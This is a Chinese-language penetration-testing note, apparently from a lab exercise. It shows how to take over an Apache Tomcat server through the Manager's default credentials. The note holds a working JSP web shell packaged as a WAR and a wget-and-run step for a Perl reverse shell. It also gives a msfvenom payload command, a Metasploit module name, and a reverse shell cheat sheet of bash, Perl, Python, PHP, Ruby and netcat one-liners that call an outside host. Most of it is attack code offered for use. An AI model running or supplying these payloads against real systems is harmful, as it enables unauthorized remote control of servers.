### 第零步

以默认密码tomcat：tomcat进入 Tomcat Web Application Manager ，发现可以上传war文件并部署


-----------------------------------------

### 写index.jsp

```jsp
<form>
    <input type="text" name="cmd">
    <input type="submit" value="Run">
</form>

<%@ page import="java.io.*" %>
<%
    String cmd = request.getParameter("cmd");
    String output = "";
    if (cmd != null) {
        String s = null;
        try {
            Process p = Runtime.getRuntime().exec(cmd,null,null);
            BufferedReader sl = new BufferedReader(new InputStreamReader(p.getInputStream()));
            while((s = sl.readLine()) != null) { output += s+"<br>";}
        }
        catch(IOException e) { e.printStackTrace();}
    }
%>

<pre><%=output  %></pre>
```

### 打包成war文件

先将index.jsp复制进入webshell文件夹

`java -cvf webshell.war ./webshell/*`

### 上传部署

http://192.168.56.101:8080/webshell/index.jsp 就是我们的shell页面

可以执行shell命令并得到回显

### 拿到shell

- https://github.com/pentestmonkey/perl-reverse-shell/blob/master/perl-reverse-shell.pl
- 修改参数
- wget -O /tmp/shell.pl http://192.168.56.1:8000/pl.pl
- perl /tmp/shell.pl
- 正在用nc监听的本机会得到一个命令提示符
- python -c ”import pty; pty.spawn(’/bin/bash‘)“

---------------------------------------------

### msfvenom

以上这么多可以用msfvenom简化

- `msfvenom -p java/jsp_shell_reverse_tcp LHOST=192.168.239.129 LPORT=12345 -f war > r_jsp_shell_12345.war`
- python -c ”import pty; pty.spawn(’/bin/bash‘)“



----------------------------------------------



其实msf可以一套帮你做完，从上传到接管shell

使用这个模块 exploit/multi/http/tomcat_mgr_upload





--------------------------


# Reverse Shell Cheat Sheet

由于urlencode所以直接输入这里的命令并不得到shell

## Bash

`bash -i >& /dev/tcp/10.0.0.1/8080 0>&1`

## PERL

`perl -e 'use Socket;$i="10.0.0.1";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`

## Python

`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`

## PHP

This code assumes that the TCP connection uses file descriptor 3.  This worked on my test system.  If it doesn’t work, try 4, 5, 6…

`php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'`

## Ruby

`ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`

## Netcat

Netcat is rarely present on production systems and even if it is there are several version of netcat, some of which don’t support the -e option.

nc -e /bin/sh 10.0.0.1 1234

If you have the wrong version of netcat installed, Jeff Price points out here that you might still be able to get your reverse shell back like this:

rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f

